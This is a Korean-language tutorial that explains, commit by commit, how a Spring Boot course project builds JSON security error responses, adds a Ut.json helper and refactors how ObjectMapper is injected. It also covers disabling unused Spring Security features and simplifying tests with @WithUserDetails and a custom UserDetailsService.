- **[45~47]** `writeValueAsString(rsData)`는 객체를 JSON 문자열로 바꿉니다. `RsData`는 레코드라서 구성 요소(`resultCode`, `statusCode`, `msg`, `data`)가 JSON 필드가 됩니다.
  - `statusCode`는 `RsData`에서 `@JsonIgnore`가 붙어 있어 빠집니다(컨트롤러 응답에서 빠지던 것과 같음).
  - `data`는 `null`이어도 빠지지 않고 `"data":null`로 들어갑니다. 그래서 응답 모양이 조금 달라집니다. 테스트는 `resultCode`와 `msg`만 확인하므로 그대로 통과합니다.
  - `msg`에 큰따옴표가 있어도 잭슨이 `\"`로 바꿔 주므로 JSON이 깨지지 않습니다.

| 경우 | 요청 | 122까지 응답 본문 | 123부터 응답 본문 |
|---|---|---|---|
| Bearer 형식 아님 | `GET /api/v1/members/me`, `Authorization: key` | `{"resultCode": "401-2", "msg": "Authorization 헤더가 Bearer 형식이 아닙니다."}` (줄바꿈·공백 포함) | `{"resultCode":"401-2","msg":"Authorization 헤더가 Bearer 형식이 아닙니다.","data":null}` |

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

### 커밋 124: 시큐리티 401·403 응답 JSON을 `ObjectMapper`로 생성 (125강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | `ObjectMapper` 필드 추가. `authenticationEntryPoint`(401)와 `accessDeniedHandler`(403)가 텍스트 블록 대신 `new RsData<Void>(...)`를 `objectMapper.writeValueAsString`으로 바꿔 작성 |

#### 코드 상세 설명

> 줄 번호는 124 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
15  @Configuration
16  @RequiredArgsConstructor
17  public class SecurityConfig {
18      private final CustomAuthenticationFilter customAuthenticationFilter;
19      private final ObjectMapper objectMapper;
...
55                                  .authenticationEntryPoint(
56                                          (request, response, authException) -> {
57                                              response.setContentType("application/json;charset=UTF-8");
58
59                                              response.setStatus(401);
60                                              response.getWriter().write(
61                                                      objectMapper.writeValueAsString(
62                                                              new RsData<Void>(
63                                                                      "401-1",
64                                                                      "로그인 후 이용해주세요."
65                                                              )
66                                                      )
67                                              );
68                                          }
69                                  )
70                                  .accessDeniedHandler(
71                                          (request, response, accessDeniedException) -> {
72                                              response.setContentType("application/json;charset=UTF-8");
73
74                                              response.setStatus(403);
75                                              response.getWriter().write(
76                                                      objectMapper.writeValueAsString(
77                                                              new RsData<Void>(
78                                                                      "403-1",
79                                                                      "권한이 없습니다."
80                                                              )
81                                                      )
82                                              );
```

- **[19]** 123과 같은 방법으로 `ObjectMapper`를 주입받습니다.
- **[62~65], [77~80]** 이번에는 던져진 예외가 없으므로 `RsData`를 직접 만듭니다. `new RsData<Void>("401-1", "로그인 후 이용해주세요.")`는 `RsData`의 두 인자 생성자로, `data`는 `null`, `statusCode`는 `resultCode` 앞부분(`401`)으로 채워집니다. 서비스·컨트롤러에서 쓰는 결과 객체와 **같은 타입**으로 응답을 만들게 되었습니다.
- 119강 설명대로 `authenticationEntryPoint`는 인증이 안 된 사람이 인증 필요한 곳에 왔을 때, `accessDeniedHandler`는 인증은 됐지만 권한이 모자랄 때 실행됩니다. 응답 모양은 123과 똑같이 `{"resultCode":"401-1","msg":"로그인 후 이용해주세요.","data":null}` 형태가 됩니다.

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

## 126강: `Ut.json.toString`으로 어디서든 간편하게 JSON 변환

125강처럼 JSON이 필요한 클래스마다 `ObjectMapper`를 주입받으면 필드와 import가 계속 늘어납니다. 또 `writeValueAsString`은 변환에 실패하면 예외를 던질 수 있어서, 쓰는 곳마다 그 처리를 신경 써야 합니다.

그래서 66강에서 JWT 도구를 모아 둔 `Ut` 클래스에 `json` 묶음을 추가합니다. 어디서든 `Ut.json.toString(객체)` 한 줄이면 JSON 문자열이 나옵니다. 필터와 `SecurityConfig`는 다시 `ObjectMapper` 주입 없이 이 함수를 씁니다.

### 커밋 125: `Ut.json.toString` 도입해 어디서든 간편하게 JSON 변환 (126강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/standard/util/Ut.java` | 정적 중첩 클래스 `json` 추가. 안에 `ObjectMapper` 하나를 만들어 두고 `toString(Object)`, `toString(Object, String defaultValue)` 제공 |
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | `ObjectMapper` 필드 삭제, `Ut.json.toString(rsData)` 사용 |
| `src/main/java/com/back/global/security/SecurityConfig.java` | `ObjectMapper` 필드 삭제, 401·403 응답에서 `Ut.json.toString(...)` 사용 |

#### 코드 상세 설명

> 줄 번호는 125 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Ut.java`**

```java
73      public static class json {
74          private static final ObjectMapper objectMapper = new ObjectMapper();
75
76          public static String toString(Object object) {
77              return toString(object, null);
78          }
79
80          public static String toString(Object object, String defaultValue) {
81              try {
82                  return objectMapper.writeValueAsString(object);
83              } catch (Exception e) {
84                  return defaultValue;
85              }
86          }
87      }
```

- **[73]** `Ut.jwt`(66강)와 같은 방식입니다. `Ut` 안에 `static` 중첩 클래스를 두어 `Ut.json.toString(...)`처럼 **분야별로 묶어** 부릅니다. 클래스 이름이 소문자 `json`인 것도 `jwt`와 맞춘 것입니다.
- **[74]** `new ObjectMapper()`로 이 클래스 전용 `ObjectMapper`를 직접 만듭니다. `static final`이므로 프로그램 전체에서 하나만 만들어집니다. 이 부분은 127강에서 바뀝니다.
- **[80~86]** 변환 중 예외가 나면 던지지 않고 `defaultValue`를 돌려줍니다. 71강의 `Ut.jwt.payload`가 잘못된 토큰이면 예외 대신 `null`을 돌려주던 것과 같은 방식입니다. 부르는 쪽은 `try-catch`를 쓸 필요가 없습니다.
- **[76~78]** 기본값을 주지 않으면 `null`을 기본값으로 씁니다.

**② `CustomAuthenticationFilter.java`**

```java
41              RsData<Void> rsData = e.getRsData();
42              response.setContentType("application/json;charset=UTF-8");
43              response.setStatus(rsData.statusCode());
44              response.getWriter().write(
45                      Ut.json.toString(rsData)
46              );
```

- **[45]** `objectMapper.writeValueAsString(rsData)` 대신 `Ut.json.toString(rsData)`입니다. `ObjectMapper` 필드(와 import)를 지웠으므로 필터는 `MemberService`, `Rq`만 주입받는 원래 모습으로 돌아갑니다.

**③ `SecurityConfig.java`**

```java
59                                              response.getWriter().write(
60                                                      Ut.json.toString(
61                                                              new RsData<Void>(
62                                                                      "401-1",
63                                                                      "로그인 후 이용해주세요."
64                                                              )
65                                                      )
66                                              );
```

- **[60]** 마찬가지로 `Ut.json.toString`으로 바꿨습니다. 403 쪽(`accessDeniedHandler`)도 똑같이 바뀌었고, `ObjectMapper` 필드는 지웠습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

## 127강: `Ut.json`이 스프링부트의 `ObjectMapper`를 쓰게 하기

126강의 `Ut.json`은 `new ObjectMapper()`로 자기만의 `ObjectMapper`를 만들었습니다. 강의 노트는 이것을 스프링부트 내부의 `ObjectMapper` **하나로 통일**하는데, 그 이유가 **메모리가 아까워서가 아니라** `application.yml`의 설정이 적용된 하나의 `ObjectMapper`로 맞추기 위해서라고 강조합니다. 스프링부트가 만든 `ObjectMapper`에는 설정 파일의 잭슨 설정이 반영되므로, 컨트롤러 응답과 `Ut.json` 결과가 항상 같은 규칙으로 만들어집니다. 직접 만든 `ObjectMapper`는 그 설정을 모릅니다.

문제는 `Ut`의 메서드가 `static`이라 스프링 빈을 주입받을 수 없다는 점입니다. 강의는 두 가지 방법을 차례로 보여 줍니다.

| 커밋 | 구조 | 평가(강의 커밋 설명) |
|---|---|---|
| 126 | `AppConfig`가 `ObjectMapper`를 받아 `static` 필드에 보관 → `Ut.json`이 `AppConfig.getObjectMapper()`를 부름 | "Ut가 AppConfig을 바라보는 **좋지 않은** 구조" |
| 127 | `AppConfig`가 시작할 때 `Ut.json.objectMapper`에 직접 넣어 줌 → `Ut`는 `AppConfig`를 모름 | "Ut가 AppConfig을 모르는 **좋은** 구조" |

강의 노트는 `standard` 패키지 안의 클래스들은 **스프링을 몰라야 한다**고 하고, 그 이유로 **재활용성**을 듭니다. `com.back.standard.util.Ut`가 `com.back.global.app.AppConfig`(스프링 설정 클래스)를 import하면, `Ut`를 다른 프로젝트로 가져갈 때 `AppConfig`까지 따라와야 합니다. 127처럼 의존 방향을 바꾸면 `Ut`는 `ObjectMapper`만 알면 되고, 누가 그 값을 넣어 주는지는 신경 쓰지 않습니다.

### 커밋 126: `Ut.json`이 `AppConfig`에 보관한 스프링 `ObjectMapper` 사용 (127강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/app/AppConfig.java` | `static ObjectMapper objectMapper` 필드(`@Getter`)와 이를 채우는 `@Autowired` 세터 추가 |
| `src/main/java/com/back/standard/util/Ut.java` | `Ut.json`의 `new ObjectMapper()` 삭제, `AppConfig.getObjectMapper()` 사용. `AppConfig` import 추가 |

#### 코드 상세 설명

> 줄 번호는 126 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `AppConfig.java`**

```java
12  @Configuration
13  public class AppConfig {
14      private static Environment environment;
15
16      @Autowired
17      public void setEnvironment(Environment environment) {
18          AppConfig.environment = environment;
19      }
...
42      @Getter
43      private static ObjectMapper objectMapper;
44
45      @Autowired
46      public void setObjectMapper(ObjectMapper objectMapper) {
47          AppConfig.objectMapper = objectMapper;
48      }
```

- **[42~48]** [14~19]의 `environment`와 똑같은 방식입니다. 스프링은 `static` 필드에 직접 주입하지 못하므로, **인스턴스 메서드(세터)에 `@Autowired`** 를 붙입니다. 스프링이 `AppConfig` 빈을 만들 때 이 메서드를 부르며 스프링부트의 `ObjectMapper` 빈을 넘겨 주고, 메서드 안에서 그것을 `static` 필드에 넣습니다. 그 뒤로는 `static` 메서드에서도 쓸 수 있습니다.
- **[42]** `static` 필드에 롬복 `@Getter`를 붙이면 `public static ObjectMapper getObjectMapper()`가 만들어집니다.

**② `Ut.java`**

```java
 3  import com.back.global.app.AppConfig;
...
73      public static class json {
74          public static String toString(Object object) {
75              return toString(object, null);
76          }
77
78          public static String toString(Object object, String defaultValue) {
79              try {
80                  return AppConfig.getObjectMapper().writeValueAsString(object);
```

- **[80]** 직접 만든 `ObjectMapper` 대신 `AppConfig`가 보관한 스프링부트의 것을 씁니다.
- **[3]** 그 대가로 `standard` 패키지의 `Ut`가 `global.app.AppConfig`를 import하게 되었습니다. 위 표에서 말한 "좋지 않은 구조"가 바로 이 줄입니다. 다음 커밋에서 없앱니다.

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

### 커밋 127: `AppConfig`가 `Ut.json`에 `ObjectMapper`를 넣어 주는 구조로 변경 (127강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/app/AppConfig.java` | `@PostConstruct` 메서드를 추가해 `Ut.json.objectMapper`에 `ObjectMapper`를 넣음 |
| `src/main/java/com/back/standard/util/Ut.java` | `AppConfig` import 삭제. `Ut.json`에 `public static ObjectMapper objectMapper` 필드를 두고 그것을 사용 |

#### 코드 상세 설명

> 줄 번호는 127 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `Ut.java`**

```java
 7  import tools.jackson.databind.ObjectMapper;
...
73      public static class json {
74          public static ObjectMapper objectMapper;
75
76          public static String toString(Object object) {
77              return toString(object, null);
78          }
79
80          public static String toString(Object object, String defaultValue) {
81              try {
82                  return objectMapper.writeValueAsString(object);
```

- **[74]** 값이 비어 있는 `public static` 필드입니다. `Ut`는 이 필드를 **누가 채우는지 모릅니다**. `import`에도 잭슨의 `ObjectMapper`만 있고 우리 프로젝트의 스프링 클래스는 없습니다.

**② `AppConfig.java`**

```java
 3  import com.back.standard.util.Ut;
 4  import jakarta.annotation.PostConstruct;
...
44      @Getter
45      private static ObjectMapper objectMapper;
46
47      @Autowired
48      public void setObjectMapper(ObjectMapper objectMapper) {
49          AppConfig.objectMapper = objectMapper;
50      }
51
52      @PostConstruct
53      public void postConstruct() {
54          Ut.json.objectMapper = objectMapper;
55      }
```

- **[52~55]** `@PostConstruct`는 스프링이 빈을 만들고 **주입(`@Autowired` 세터 호출 포함)을 모두 끝낸 직후에 한 번** 부르는 메서드입니다. 그 시점에는 [48~50]에서 `objectMapper`가 이미 채워져 있으므로, 그것을 `Ut.json.objectMapper`에 넣어 줍니다.
- **[3]** 이제 import 방향이 `global.app.AppConfig` → `standard.util.Ut`입니다. 스프링을 아는 쪽(`AppConfig`)이 스프링을 모르는 쪽(`Ut`)을 아는 것은 괜찮습니다. 반대가 문제였습니다.
- [44~50]의 `AppConfig.objectMapper` 필드와 게터는 남아 있습니다. `Ut`는 더 이상 쓰지 않지만 지우지 않았습니다(강의 원본 그대로).

| | 커밋 125 | 커밋 126 | 커밋 127 |
|---|---|---|---|
| `Ut.json`의 `ObjectMapper` | `new ObjectMapper()` (설정 반영 안 됨) | `AppConfig.getObjectMapper()` | `AppConfig`가 넣어 준 필드 |
| `Ut` → `AppConfig` 의존 | 없음 | 있음 (나쁨) | 없음 |

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

## 128강: 액션 메서드의 `@Transactional`, `@Operation` 주기적으로 점검하기

기능을 계속 추가하다 보면 어노테이션을 빠뜨리기 쉽습니다. 강사는 주기적으로 모든 액션 메서드를 훑어보며 두 가지를 확인하라고 합니다.

**`@Transactional` 기준** (강의 노트)

| 액션 메서드가 하는 DB 작업 | 붙일 어노테이션 | 예 |
|---|---|---|
| 쓰기·수정·삭제 중 하나라도 있음 | `@Transactional` | 가입, 글 작성·수정·삭제 |
| 조회만 함 | `@Transactional(readOnly = true)` | 로그인, 내 정보, 목록·단건 조회 |
| DB 작업이 아예 없음 | 붙이지 않음 | 로그아웃(쿠키만 지움) |

**`@Operation`** 은 무조건 달아 줍니다. springdoc이 Swagger UI(`/swagger-ui/index.html`)에서 각 API 옆에 `summary`를 설명으로 보여 줍니다.

점검해 보니 `@Transactional`은 기준대로 붙어 있었고, 회원·관리자 컨트롤러에 `@Operation`이 빠져 있었습니다.

### 커밋 128: 액션 메서드에 빠진 `@Operation` 추가 (128강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/member/member/controller/ApiV1MemberController.java` | `join`, `login`, `logout`, `me`에 `@Operation(summary = ...)` 추가 |
| `src/main/java/com/back/domain/member/member/controller/ApiV1AdmMemberController.java` | `getItems`, `getItem`에 `@Operation` 추가 |
| `src/main/java/com/back/domain/post/post/controller/ApiV1AdmPostController.java` | `count`에 `@Operation` 추가 |

동작은 바뀌지 않고 Swagger 문서만 바뀝니다.

#### 코드 상세 설명

> 줄 번호는 128 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1MemberController.java`**

```java
 44      @PostMapping
 45      @Transactional
 46      @Operation(summary = "가입")
 47      public RsData<MemberDto> join(
...
 81      @PostMapping("/login")
 82      @Transactional(readOnly = true)
 83      @Operation(summary = "로그인")
 84      public RsData<MemberLoginResBody> login(
...
112      @DeleteMapping("/logout")
113      @Operation(summary = "로그아웃")
114      public RsData<Void> logout() {
...
125      @GetMapping("/me")
126      @Transactional(readOnly = true)
127      @Operation(summary = "내 정보")
128      public MemberWithUsernameDto me() {
```

- **[46], [83], [113], [127]** `@Operation(summary = "...")`은 `io.swagger.v3.oas.annotations.Operation`입니다. 글 컨트롤러(`ApiV1PostController`)에는 이미 `"다건 조회"`, `"작성"` 같은 `summary`가 붙어 있었고, 같은 형식으로 맞췄습니다.
- 위 표의 기준을 그대로 보여 주는 곳입니다.
  - **[45]** 가입은 회원을 저장하므로 `@Transactional`.
  - **[82]** 로그인은 회원을 찾아 비밀번호를 비교만 하므로 `readOnly = true`.
  - **[112~114]** 로그아웃은 쿠키만 지우고 DB를 쓰지 않으므로 `@Transactional`이 없습니다.
  - **[126]** 내 정보는 조회만 하므로 `readOnly = true`.
- 관리자 컨트롤러의 `getItems`(`"다건 조회"`), `getItem`(`"단건 조회"`), `count`(`"전체 글 개수"`)도 같은 식으로 추가했습니다.

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

## 129강: REST API에서 쓰지 않는 시큐리티 기능은 명시적으로 끄기

스프링 시큐리티는 원래 서버가 HTML을 그려 주는 방식(타임리프 등)을 기준으로 여러 기능을 기본으로 켜 둡니다. 로그인 폼, 로그아웃 처리, HTTP Basic 인증, 세션 관리 등입니다. 우리는 REST API이고, 로그인·로그아웃·인증을 모두 직접 구현했으므로(`ApiV1MemberController`, `CustomAuthenticationFilter`) 이 기능들은 쓰지 않습니다.

강의 제목대로 **필수는 아니지만**, 쓰지 않는 기능을 `SecurityConfig`에서 명시적으로 꺼 두면 읽는 사람이 "이 프로젝트는 시큐리티의 어떤 기능을 쓰고 어떤 것을 안 쓰는지" 한눈에 알 수 있습니다.

### 커밋 129: 쓰지 않는 시큐리티 기능(`formLogin` 등) 명시적으로 끄기 (129강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/SecurityConfig.java` | `formLogin`, `logout`, `httpBasic`, `sessionManagement`를 `AbstractHttpConfigurer::disable`로 끄는 4줄 추가 |

#### 코드 상세 설명

> 줄 번호는 129 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `SecurityConfig.java`**

```java
50                  .csrf(AbstractHttpConfigurer::disable)
51                  .formLogin(AbstractHttpConfigurer::disable)
52                  .logout(AbstractHttpConfigurer::disable)
53                  .httpBasic(AbstractHttpConfigurer::disable)
54                  .sessionManagement(AbstractHttpConfigurer::disable)
55                  .addFilterBefore(customAuthenticationFilter, UsernamePasswordAuthenticationFilter.class)
```

- **[50]** `csrf`는 97강부터 이미 같은 방식으로 꺼 두었습니다. `AbstractHttpConfigurer::disable`은 "이 설정 객체의 `disable()`을 불러라"라는 메서드 참조입니다.
- **[51] `formLogin`** 시큐리티가 제공하는 로그인 폼 페이지와 그 처리. 우리는 `POST /api/v1/members/login`으로 직접 로그인합니다.
- **[52] `logout`** 시큐리티의 기본 로그아웃 처리. 우리는 `DELETE /api/v1/members/logout`으로 쿠키를 직접 지웁니다.
- **[53] `httpBasic`** 요청마다 아이디·비밀번호를 헤더에 담아 보내는 HTTP Basic 인증. 우리는 `Authorization: Bearer {apiKey} {accessToken}` 형식을 씁니다.
- **[54] `sessionManagement`** 로그인 상태를 서버 세션에 저장하는 관리 기능. 우리는 매 요청마다 apiKey·엑세스 토큰으로 인증하고 결과를 그 요청의 `SecurityContext`에만 둡니다(124강).

| 끈 기능 | 시큐리티 기본 방식 | 우리 프로젝트의 방식 |
|---|---|---|
| `formLogin` | 로그인 폼 페이지 | `POST /api/v1/members/login` (JSON) |
| `logout` | 시큐리티 로그아웃 처리 | `DELETE /api/v1/members/logout` |
| `httpBasic` | 헤더에 아이디·비밀번호 | `Authorization: Bearer {apiKey} {accessToken}` |
| `sessionManagement` | 서버 세션에 로그인 상태 저장 | 요청마다 필터가 인증 |

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

## 130강: `@WithUserDetails`로 테스트의 인증 보일러플레이트 제거

지금까지 로그인이 필요한 테스트는 모두 이렇게 시작했습니다.

```java
Member actor = memberService.findByUsername("user1").get();
String actorApiKey = actor.getApiKey();
...
        .header("Authorization", "Bearer " + actorApiKey)
```

스프링 시큐리티 테스트 라이브러리(96강에서 `spring-boot-starter-security-test`로 추가)의 **`@WithUserDetails("user1")`** 를 테스트 메서드에 붙이면, 그 테스트는 **이미 user1로 인증된 상태**로 실행됩니다. 위의 세 줄이 필요 없어집니다.

이것이 가능한 것은 123강 덕분입니다. `@WithUserDetails`는 요청을 보내기 전에 `SecurityContext`에 인증 정보를 직접 넣어 둡니다. 요청에는 apiKey가 없으므로 우리 필터는 인증을 건너뛰지만(110강, 인증정보가 없으면 그냥 통과), `SecurityContext`에는 이미 사용자가 있어서 `authenticated()`, `hasRole("ADMIN")` 규칙을 통과합니다. 그리고 123강부터 `rq.getActor()`가 `SecurityContextHolder`에서 사용자를 꺼내므로 컨트롤러도 이 사용자를 그대로 씁니다. 122강처럼 필터가 `rq.setActor`를 해 줘야만 했다면 이 방법은 통하지 않았을 것입니다.

그런데 `@WithUserDetails`는 `"user1"`이라는 **username만으로 사용자 정보를 불러와야** 합니다. 그 일을 하는 것이 시큐리티의 **`UserDetailsService`** 입니다.

**`UserDetailsService`가 테스트에서 하는 역할** (강의 노트)

- `@WithUserDetails`를 쓰면 스프링 시큐리티는 `UserDetailsService` 구현체로 지정한 username의 회원 정보를 불러옵니다.
- 즉 `"user1"`로 인증된 상태를 만들려면 `UserDetailsService`가 `"user1"`에 해당하는 회원 정보를 돌려줘야 합니다.
- 제대로 구현되어 있지 않으면 인증된 사용자 정보를 넣을 수 없어 테스트가 실패합니다.

**`UserDetailsService`의 원래 역할** (강의 노트, 타임리프 같은 폼 로그인 기준)

- "이 사람이 진짜 우리 회원이 맞는지" 확인해 주는 역할입니다. 사이트 회원 명부를 들고 있는 선생님에 비유할 수 있습니다.
- 로그인 폼에 아이디를 입력하면 `loadUserByUsername`으로 회원을 찾아 정보(아이디, 비밀번호, 권한 등)를 시큐리티에 알려 줍니다.
- 시큐리티는 폼으로 입력된 비밀번호와 돌려받은 객체의 비밀번호를 비교해 맞는지 확인합니다.
- 회원이 없으면 "이런 회원 없어!"라고 알려 로그인을 막습니다.
- REST API인 우리 프로젝트는 인증을 직접 구현하므로 실제 요청 처리에서는 이 구현체를 쓰지 않습니다. **테스트의 `@WithUserDetails`를 위해** 만듭니다.

커밋은 셋입니다. 테스트 하나에 먼저 적용해 실패를 확인하고(130), `UserDetailsService` 구현체를 등록해 통과시킨 뒤(131), 나머지 테스트에 모두 적용합니다(132).

### 커밋 130: 관리자 회원 다건조회 테스트에 `@WithUserDetails` 적용 (130강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java` | `t1`(다건조회)에 `@WithUserDetails("admin")`을 붙이고, apiKey를 꺼내 `Authorization` 헤더에 싣던 코드 삭제 |

아직 우리 회원 DB에서 사용자를 불러오는 `UserDetailsService`가 없어서 `t1`이 **실패하는 커밋**입니다(강의 커밋 설명: "UserDetailsService 구현체 없어서 실패"). 실패 메시지는 `Unable to create SecurityContext using @WithUserDetails(... value="admin")`이고, 원인은 `UsernameNotFoundException: user not found`입니다. 우리가 등록한 `UserDetailsService`가 없으니 `admin`을 찾지 못한 것입니다.

#### 코드 상세 설명

> 줄 번호는 130 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1AdmMemberControllerTest.java`**

```java
11  import org.springframework.security.test.context.support.WithUserDetails;
...
33      @Test
34      @DisplayName("다건조회")
35      @WithUserDetails("admin")
36      void t1() throws Exception {
37          ResultActions resultActions = mvc
38                  .perform(
39                          get("/api/v1/adm/members")
40                  )
41                  .andDo(print());
```

- **[35]** 이 테스트를 `admin`으로 인증된 상태에서 실행하라는 뜻입니다. 테스트 실행 전에 `UserDetailsService.loadUserByUsername("admin")`을 불러 받은 `UserDetails`로 `Authentication`을 만들고 `SecurityContext`에 넣습니다.
- **[37~41]** `Member actor = memberService.findByUsername("admin").get();`, `String actorApiKey = actor.getApiKey();`, `.header("Authorization", "Bearer " + actorApiKey)` 세 줄이 사라졌습니다. 요청에는 인증 정보가 전혀 없습니다.

**테스트 결과**: `./gradlew test` 38개 중 1개 실패

- 실패: `ApiV1AdmMemberControllerTest > 다건조회`

### 커밋 131: `UserDetailsService` 구현체 등록, 권한 목록을 `Member`로 이동 (130강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/security/CustomUserDetailsService.java` | 새 파일. `UserDetailsService`를 구현해 username으로 회원을 찾아 `SecurityUser`로 돌려줌 |
| `src/main/java/com/back/domain/member/member/entity/Member.java` | 회원의 권한 목록을 돌려주는 `getAuthorities()`와 `getAuthoritiesAsStringList()` 추가 |
| `src/main/java/com/back/global/security/CustomAuthenticationFilter.java` | 권한 목록을 직접 만들던 코드(118강) 삭제, `member.getAuthorities()` 사용 |

필터와 `CustomUserDetailsService` 두 곳에서 권한 목록이 필요해졌으므로, 그 계산을 `Member`로 옮겨 한 곳에서만 관리합니다. 130에서 실패한 `t1`이 통과합니다.

#### 코드 상세 설명

> 줄 번호는 131 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `CustomUserDetailsService.java`**

```java
11  @Service
12  @RequiredArgsConstructor
13  public class CustomUserDetailsService implements UserDetailsService {
14      private final MemberService memberService;
15
16      @Override
17      public UserDetails loadUserByUsername(String username) throws UsernameNotFoundException {
18          Member member = memberService.findByUsername(username)
19                  .orElseThrow(() -> new UsernameNotFoundException("사용자를 찾을 수 없습니다."));
20
21          return new SecurityUser(
22                  member.getId(),
23                  member.getUsername(),
24                  member.getNickname(),
25                  member.getAuthorities()
26          );
27      }
28  }
```

- **[11]** `@Service`로 빈 등록합니다. 시큐리티는 `UserDetailsService` 타입의 빈을 찾아 `@WithUserDetails`에 씁니다.
- **[13]** `UserDetailsService`는 메서드 `loadUserByUsername` 하나뿐인 인터페이스입니다. "username을 주면 `UserDetails`를 돌려줘라"가 약속의 전부입니다.
- **[18~19]** DB에서 회원을 찾고, 없으면 시큐리티가 정한 예외 `UsernameNotFoundException`을 던집니다.
- **[21~26]** 115강의 `SecurityUser`로 돌려줍니다. 필터가 만드는 것과 같은 타입이므로 `rq.getActor()`(123강)의 `instanceof SecurityUser` 검사를 통과하고, 같은 방식으로 `Member`가 복원됩니다. 테스트에서도 실제 요청과 **똑같은 모양의 사용자**가 `SecurityContext`에 들어갑니다.
  - **[24]** 필터는 `member.getName()`, 여기는 `member.getNickname()`입니다. `getName()`이 `nickname`을 돌려주므로 값은 같습니다(강의 원본 그대로).

**② `Member.java`**

```java
52      public boolean isAdmin() {
53          if ("system".equals(username)) return true;
54          if ("admin".equals(username)) return true;
55
56          return false;
57      }
58
59      public Collection<? extends GrantedAuthority> getAuthorities() {
60          return getAuthoritiesAsStringList()
61                  .stream()
62                  .map(SimpleGrantedAuthority::new)
63                  .toList();
64      }
65
66      private List<String> getAuthoritiesAsStringList() {
67          List<String> authorities = new ArrayList<>();
68
69          if (isAdmin())
70              authorities.add("ROLE_ADMIN");
71
72          return authorities;
73      }
```

- **[66~73]** 권한 이름을 문자열 목록으로 만듭니다. 관리자면 `"ROLE_ADMIN"`이 들어가고, 아니면 빈 목록입니다. 118강에서 필터에 쓴 규칙과 같습니다. 나중에 권한이 늘어나면 여기에 `if`만 추가하면 됩니다.
- **[59~64]** 그 문자열을 하나씩 `SimpleGrantedAuthority`로 감쌉니다. `SimpleGrantedAuthority::new`는 `s -> new SimpleGrantedAuthority(s)`와 같습니다. 시큐리티는 권한을 `GrantedAuthority` 타입으로 받기 때문입니다(118강).

**③ `CustomAuthenticationFilter.java`**

```java
120          UserDetails user = new SecurityUser(
121                  member.getId(),
122                  member.getUsername(),
123                  member.getName(),
124                  member.getAuthorities()
125          );
```

- **[124]** 이 위에 있던 `Collection<? extends GrantedAuthority> authorities = member.isAdmin() ? List.of(new SimpleGrantedAuthority("ROLE_ADMIN")) : List.of();` 두 줄을 지우고 `member.getAuthorities()`를 넘깁니다. 동작은 같습니다.
- 엑세스 토큰으로 만든 `Member`(username만 있고 DB 조회 없음)도 `isAdmin()`이 username으로 판단하므로 권한이 올바르게 나옵니다.

**테스트 결과**: `./gradlew test` 전체 통과 (38개)

### 커밋 132: 나머지 테스트에도 `@WithUserDetails` 적용 (130강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/test/java/com/back/domain/member/member/controller/ApiV1AdmMemberControllerTest.java` | `t2`, `t3`, `t4`에 `@WithUserDetails("admin")` 또는 `("user1")` 적용 |
| `src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java` | `t3`(내 정보)에 `@WithUserDetails("user1")` 적용 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1AdmPostControllerTest.java` | `t1`(count)에 `@WithUserDetails("admin")` 적용 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | 글 작성·수정·삭제 관련 8개 테스트에 적용 |
| `src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java` | 댓글 작성·수정·삭제 관련 5개 테스트에 적용 |

모든 테스트에서 apiKey를 꺼내 헤더에 싣던 코드가 사라져 77줄이 줄었습니다. 다만 apiKey·엑세스 토큰·쿠키로 인증하는 과정 자체를 확인하는 테스트(`ApiV1MemberControllerTest`의 `내 정보, with apiKey Cookie`, `엑세스 토큰이 만료되었거나 유효하지 않다면 apiKey를 통해서 재발급` 등)는 그 과정을 검사하는 것이 목적이므로 그대로 둡니다.

#### 코드 상세 설명

> 줄 번호는 132 커밋 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostControllerTest.java`** (글 수정, 대표 예)

```java
257      @Test
258      @DisplayName("글 수정")
259      @WithUserDetails("user1")
260      void t2() throws Exception {
261          int id = 1;
262
263          ResultActions resultActions = mvc
264                  .perform(
265                          put("/api/v1/posts/" + id)
266                                  .contentType(MediaType.APPLICATION_JSON)
267                                  .content("""
268                                          {
